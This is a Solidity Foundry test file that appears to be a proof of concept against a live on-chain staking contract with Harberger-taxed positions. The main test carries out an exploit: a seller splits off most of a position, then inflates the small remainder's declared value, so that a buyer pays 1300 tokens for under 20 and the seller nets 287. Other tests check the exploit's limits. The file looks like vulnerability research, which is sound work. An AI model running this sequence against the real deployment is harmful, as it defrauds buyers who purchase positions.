// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
interface IERC20 { function approve(address,uint256) external returns (bool); function transfer(address,uint256) external returns (bool); function balanceOf(address) external view returns (uint256); }
interface IAppStaking {
    struct Position { uint256 amount; uint256 declaredValue; uint256 rewardPerTokenPaid; uint256 rewards; uint256 withdrawCooldownEnd; uint256 withdrawCooldownStart; uint256 buyCooldownEnd; uint256 taxPerSecond; uint256 taxCredit; uint256 lastTaxCollectionTime; }
    function createPosition(address to, uint256 amount, uint256 declaredValue, uint256 minLockDuration) external returns (uint256 tokenId, uint256 taxPaid);
    function splitPosition(uint256 tokenId, uint256 splitRatio, address to) external returns (uint256 newTokenId);
    function increaseAmount(uint256 tokenId, uint256 additionalAmount, uint256 addtionalDeclaredValue) external returns (uint256 depositFee);
    function buyPosition(uint256 tokenId) external;
    function positions(uint256 tokenId) external view returns (Position memory);
    function ownerOf(uint256 tokenId) external view returns (address);
    function totalStaked() external view returns (uint256);
    function variables() external view returns (uint256,uint256,uint256,uint256,uint256,uint256,uint256);
    function lastId() external view returns (uint256);
}
interface Vm { function prank(address) external; function snapshotState() external returns (uint256); function revertToState(uint256) external returns (bool); }
contract RezerveLiveTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant RZR = 0xb4444468e444f89e1c2CAc2F1D3ee7e336cBD1f5;
    address constant STAKING = 0xcD43c9c6ECCA33a0C3EF6E509f7559c5C5e46399;
    address constant WHALE = 0xe97493f0999F14D0F38293b55a316Cf22af0b53c;
    IAppStaking staking = IAppStaking(STAKING);
    IERC20 rzr = IERC20(RZR);
    address seller = address(0x5E11);
    address buyer = address(0xB0B1);
    address buyer2 = address(0xB0B2);
    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);
    function setUp() public {
        vm.prank(WHALE); rzr.transfer(seller, 5000e18);
        vm.prank(WHALE); rzr.transfer(buyer, 5000e18);
        vm.prank(WHALE); rzr.transfer(buyer2, 5000e18);
        vm.prank(seller); rzr.approve(STAKING, type(uint256).max);
        vm.prank(buyer); rzr.approve(STAKING, type(uint256).max);
        vm.prank(buyer2); rzr.approve(STAKING, type(uint256).max);
    }
    function test_positive_frontrun() public {
        uint256 buyerStart = rzr.balanceOf(buyer);
        uint256 sellerStart = rzr.balanceOf(seller);
        uint256 g0 = gasleft();
        vm.prank(seller);
        (uint256 tokenId, uint256 taxPaid) = staking.createPosition(seller, 1000e18, 1300e18, 0);
        uint256 gCreate = g0 - gasleft();
        vm.prank(seller);
        uint256 newId = staking.splitPosition(tokenId, 0.99e18, seller);
        uint256 gSplit = g0 - gasleft() - gCreate;
        IAppStaking.Position memory small = staking.positions(tokenId);
        vm.prank(seller);
        staking.increaseAmount(tokenId, 0, 1300e18 - small.declaredValue);
        uint256 gInc = g0 - gasleft() - gCreate - gSplit;
        small = staking.positions(tokenId);
        vm.prank(buyer);
        uint256 g1 = gasleft();
        staking.buyPosition(tokenId);
        uint256 gBuy = g1 - gasleft();
        IAppStaking.Position memory bought = staking.positions(tokenId);
        IAppStaking.Position memory kept = staking.positions(newId);
        emit log_named_uint("tokenId", tokenId);
        emit log_named_uint("taxPaid", taxPaid);
        emit log_named_uint("gas_create", gCreate);
        emit log_named_uint("gas_split", gSplit);
        emit log_named_uint("gas_increase", gInc);
        emit log_named_uint("gas_buy", gBuy);
        emit log_named_uint("buyer_paid", buyerStart - rzr.balanceOf(buyer));
        emit log_named_uint("bought_amount", bought.amount);
        emit log_named_uint("bought_declared", bought.declaredValue);
        emit log_named_uint("kept_amount", kept.amount);
        emit log_named_uint("kept_declared", kept.declaredValue);
        emit log_named_uint("seller_cash_delta", rzr.balanceOf(seller) - sellerStart);
        emit log_named_uint("seller_economic_gain", rzr.balanceOf(seller) - sellerStart + kept.amount);
        require(buyerStart - rzr.balanceOf(buyer) == 1300e18, "price");
        require(bought.amount < 20e18, "small amount");
        require(rzr.balanceOf(seller) - sellerStart == 287e18, "seller cash");
    }
    function test_negative_self_buy_reverts() public {
        vm.prank(seller);
        (uint256 tokenId,) = staking.createPosition(seller, 1000e18, 1300e18, 0);
        vm.prank(seller);
        uint256 newId = staking.splitPosition(tokenId, 0.99e18, seller);
        IAppStaking.Position memory small = staking.positions(tokenId);
        vm.prank(seller);
        staking.increaseAmount(tokenId, 0, 1300e18 - small.declaredValue);
        (bool ok, bytes memory ret) = address(staking).call(abi.encodeWithSelector(staking.buyPosition.selector, tokenId));
        emit log_named_uint("self_buy_success", ok ? 1 : 0);
        emit log_named_uint("newId", newId);
        require(!ok, "self buy must revert");
    }
    function test_negative_two_attacker_addresses_no_profit() public {
        // buyer2 acts as colluding "victim": combined economic position must lose the 1% resell fee.
        uint256 combinedStart = rzr.balanceOf(seller) + rzr.balanceOf(buyer2);
        vm.prank(seller);
        (uint256 tokenId,) = staking.createPosition(seller, 1000e18, 1300e18, 0);
        vm.prank(seller);
        uint256 newId = staking.splitPosition(tokenId, 0.99e18, seller);
        IAppStaking.Position memory small = staking.positions(tokenId);
        vm.prank(seller);
        staking.increaseAmount(tokenId, 0, 1300e18 - small.declaredValue);
        vm.prank(buyer2);
        staking.buyPosition(tokenId);
        uint256 combinedEnd = rzr.balanceOf(seller) + rzr.balanceOf(buyer2);
        uint256 stakedAmount = staking.positions(tokenId).amount + staking.positions(newId).amount;
        emit log_named_uint("combined_liquid_loss", combinedStart - combinedEnd);
        emit log_named_uint("combined_staked", stakedAmount);
        emit log_named_uint("combined_economic_delta_abs", combinedStart - (combinedEnd + stakedAmount));
        require(combinedEnd + stakedAmount < combinedStart, "must lose fee");
    }
    function test_negative_no_restore() public {
        // Without the zero-stake declaredValue restore, buyer gets ~10 RZR for ~13 RZR (same 1.3x ratio as entry).
        vm.prank(seller);
        (uint256 tokenId,) = staking.createPosition(seller, 1000e18, 1300e18, 0);
        vm.prank(seller);
        uint256 newId = staking.splitPosition(tokenId, 0.99e18, seller);
        IAppStaking.Position memory small = staking.positions(tokenId);
        uint256 buyerStart = rzr.balanceOf(buyer);
        vm.prank(buyer);
        staking.buyPosition(tokenId);
        IAppStaking.Position memory bought = staking.positions(tokenId);
        emit log_named_uint("no_restore_declared", small.declaredValue);
        emit log_named_uint("no_restore_bought_amount", bought.amount);
        emit log_named_uint("no_restore_buyer_paid", buyerStart - rzr.balanceOf(buyer));
        emit log_named_uint("newId_unused", newId);
        // price/amount ratio stays ~1.3 like any honest position
        require((buyerStart - rzr.balanceOf(buyer)) * 100 < bought.amount * 150, "ratio sane");
    }
    function test_live_state_checks() public {
        (uint256 ht,uint256 rf,uint256 wc,uint256 bc,,,) = staking.variables();
        emit log_named_uint("harbergerTaxRate", ht);
        emit log_named_uint("resellFeeRate", rf);
        emit log_named_uint("withdrawCooldown", wc);
        emit log_named_uint("buyCooldown", bc);
        emit log_named_uint("totalStaked", staking.totalStaked());
        emit log_named_uint("lastId", staking.lastId());
    }
}
